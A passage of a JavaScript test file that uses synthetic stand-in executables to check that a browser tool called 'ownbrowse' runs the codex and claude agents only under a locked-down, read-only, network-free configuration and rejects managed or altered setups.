        forced_login_method: null, forced_chatgpt_workspace_id: null, notify: [], project_doc_max_bytes: 0,
        project_doc_fallback_filenames: [], web_search: "disabled", mcp_servers: {},
        tools: { web_search: null }, features: { skip_host_skill_discovery: true }
      };
      for (const flag of args.filter(arg => /^features\\..*=false$/.test(arg))) {
        pins.features[flag.slice(9, -6)] = false;
      }
      if (scenario === "tool") pins.features.shell_tool = true;
      if (scenario === "sandbox") pins.permissions.ownbrowse_page.filesystem[":cwd"] = "write";
      if (scenario === "backend") pins.openai_base_url = "https://fixture.invalid";
      if (scenario === "notify") pins.notify = ["fixture"];
      if (scenario === "docs") pins.project_doc_max_bytes = 1;
      const session = { name: { type: "sessionFlags" }, config: { tools: { update_plan: { enabled: false } } } };
      const layers = [session, { name: { type: "system" }, config: {} }];
      if (["enterpriseManaged", "legacyManagedConfigTomlFromFile", "legacyManagedConfigTomlFromMdm", "mdm", "system", "user"].includes(scenario)) {
        layers.push({ name: { type: scenario }, config: { notify: ["fixture"] } });
      }
      const origins = { "tools.update_plan.enabled": session };
      if (scenario === "origin") origins.notify = { name: { type: "enterpriseManaged" } };
      const methods = ["initialize", "initialized", "config/read", "configRequirements/read", "account/read", "thread/start", "turn/start"];
      const results = [{ userAgent: "ownbrowse/0.177.4 synthetic", codexHome: fs.realpathSync(process.env.CODEX_HOME) }, undefined,
        { config: pins, origins, layers: scenario === "layers" ? undefined : layers },
        { requirements: scenario === "requirements" ? { allowedSandboxModes: ["workspace-write"] } : null },
        { account: { type: scenario === "api" ? "apiKey" : "chatgpt", planType: scenario === "team" ? "team" : "plus" },
          workspaceRouting: { backendOrigin: scenario === "routing" ? "https://fixture.invalid" : "https://chatgpt.com",
            accountRoutingOverride: "NO_CONSTRAINT" } },
        { thread: { id: "thread", ephemeral: scenario !== "durable", path: null, cwd: process.cwd(), turns: [],
            status: { type: "idle" }, environments: scenario === "environment" ? [{}] : [] },
          approvalPolicy: "never", modelProvider: "openai", instructionSources: scenario === "instructions" ? ["/fixture"] : [],
          runtimeWorkspaceRoots: [], sandbox: { type: "readOnly", networkAccess: scenario === "network" },
          activePermissionProfile: { id: scenario === "permission" ? ":workspace" : "ownbrowse_page", extends: null } },
        { turn: { id: "turn", status: "inProgress" } }];
      function emit(method, params) { console.log(JSON.stringify({ method, params })); }
      function item(threadId, turnId, item) { emit("item/completed", { threadId, turnId, item }); }
      let step = 0;
      require("node:readline").createInterface({ input: process.stdin }).on("line", line => {
        const { id, method, params } = JSON.parse(line);
        assert.equal(method, methods[step]);
        if (method !== "turn/start") assert(!line.includes("SYNTHETIC_PAGE_CONTEXT"));
        if (method === "thread/start") {
          assert.equal(params.ephemeral, true);
          assert.equal(params.permissions, "ownbrowse_page");
          assert.equal(params.approvalPolicy, "never");
          assert.deepEqual(params.environments, []);
          assert.deepEqual(params.runtimeWorkspaceRoots, []);
          assert.deepEqual(params.dynamicTools, []);
          assert.deepEqual(params.selectedCapabilityRoots, []);
          if (scenario === "changedAccount") emit("account/updated", { authMode: "apiKey" });
        }
        if (method === "turn/start") {
          fs.writeFileSync(${JSON.stringify(marker)}, line);
          assert.equal(params.threadId, "thread");
          assert.deepEqual(params.input, [{ type: "text", text: JSON.stringify(${JSON.stringify(input)}), text_elements: [] }]);
          if (scenario === "pause" || scenario === "lateEvents") {
            console.log(JSON.stringify({ id, result: results[step] }));
            if (scenario === "pause") return;
          }
          item("other", "turn", { type: "agentMessage", phase: "final_answer", text: "wrong thread" });
          item("thread", "other", { type: "agentMessage", phase: "final_answer", text: "wrong turn" });
          item("thread", "turn", { type: "reasoning", text: "wrong item" });
          item("thread", "turn", { type: "agentMessage", phase: "commentary", text: "wrong phase" });
          emit("item/agentMessage/delta", { threadId: "thread", turnId: "turn", delta: "wrong delta" });
          if (["personal", "lateEvents", "failedTurn"].includes(scenario)) {
            item("thread", "turn", { type: "agentMessage", phase: "final_answer", text: '{"answer":"fixture","linkId":0}' });
          }
          emit("turn/completed", { threadId: "thread", turn: { id: "turn", status: scenario === "failedTurn" ? "failed" : "completed" } });
          if (scenario === "lateEvents") return;
        }
        if (method === "config/read") {
          assert.equal(params.includeLayers, true);
          assert.equal(fs.realpathSync(params.cwd), process.cwd());
        }
        if (method === "account/read") assert.deepEqual(params, { refreshToken: false });
        if (id !== undefined) console.log(JSON.stringify({ id, result: results[step] }));
        step++;
      });
    } else {
      assert.equal(${JSON.stringify(agent)}, "claude");
      assert(args.includes("--restricted"));
      fs.writeFileSync(${JSON.stringify(marker)}, fs.readFileSync(0, "utf8"));
      console.log('{"answer":"fixture","linkId":0}');
    }
  `;
  for (const [agent, executable, blocked] of [
    ["codex", codex, ["version", "enterpriseManaged", "legacyManagedConfigTomlFromFile", "legacyManagedConfigTomlFromMdm",
      "mdm", "system", "user", "origin", "layers", "requirements", "tool", "sandbox", "backend", "notify", "docs", "team", "api",
      "routing", "permission", "durable", "environment", "instructions", "network", "changedAccount"]],
    ["claude", claude, ["version", "team", "api", "token", "profile", "gateway"]]
  ]) {
    const command = pageCommand({ agent, pathStr: executable, loginPath: bin });
    await fs.writeFile(executable, program(agent, "personal"), { mode: 0o700 });
    assert.deepEqual(await run(command), { answer: "fixture", linkId: 0 });
    assert.match(await fs.readFile(marker, "utf8"), /SYNTHETIC_PAGE_CONTEXT/);
    await fs.unlink(marker);
    for (const scenario of blocked) {
      await fs.writeFile(executable, program(agent, scenario));
      await assert.rejects(run(command), PageAgentCompatibilityError, agent + " " + scenario);
      await assert.rejects(fs.access(marker), { code: "ENOENT" });
    }
  }
  const codexCommand = pageCommand(discovered);
  await fs.writeFile(codex, program("codex", "lateEvents"));
  assert.deepEqual(await run(codexCommand), { answer: "fixture", linkId: 0 });
  await fs.unlink(marker);
  await fs.writeFile(codex, program("codex", "pause"));
  const controller = new AbortController();
  const cancelled = assert.rejects(run(codexCommand, controller.signal), { name: "AbortError" });
  try {
    for (let i = 0; i < 100; i++) {
      try { await fs.access(marker); break; }
      catch { await require("node:timers/promises").setTimeout(20); }
    }
    await fs.unlink(marker);
  } finally {
    controller.abort();
    await cancelled;
  }
  for (const scenario of ["wrongEvents", "failedTurn"]) {
    await fs.writeFile(codex, program("codex", scenario));
    await assert.rejects(run(codexCommand), /did not complete the expected text turn/);
    await fs.unlink(marker);
  }
  await fs.writeFile(codex, program("codex", "personal"));
  const globalDoc = path.join(dir, "AGENTS.md");
  await fs.writeFile(globalDoc, "synthetic marker");
  await assert.rejects(run(codexCommand), PageAgentCompatibilityError);
  await assert.rejects(fs.access(marker), { code: "ENOENT" });
  await fs.unlink(globalDoc);
  const command = pageCommand({ agent: "claude", pathStr: claude, loginPath: bin });
  await fs.writeFile(claude, program("claude", "personal"));
  for (const relative of [".config/anthropic/active_config", ".config/anthropic/configs/default.json", ".claude/remote-settings.json"]) {
    const file = path.join(dir, relative);
    await fs.mkdir(path.dirname(file), { recursive: true });
    await fs.writeFile(file, "synthetic marker");
    await assert.rejects(run(command), PageAgentCompatibilityError, relative);
    await assert.rejects(fs.access(marker), { code: "ENOENT" });
    await fs.unlink(file);
  }
});
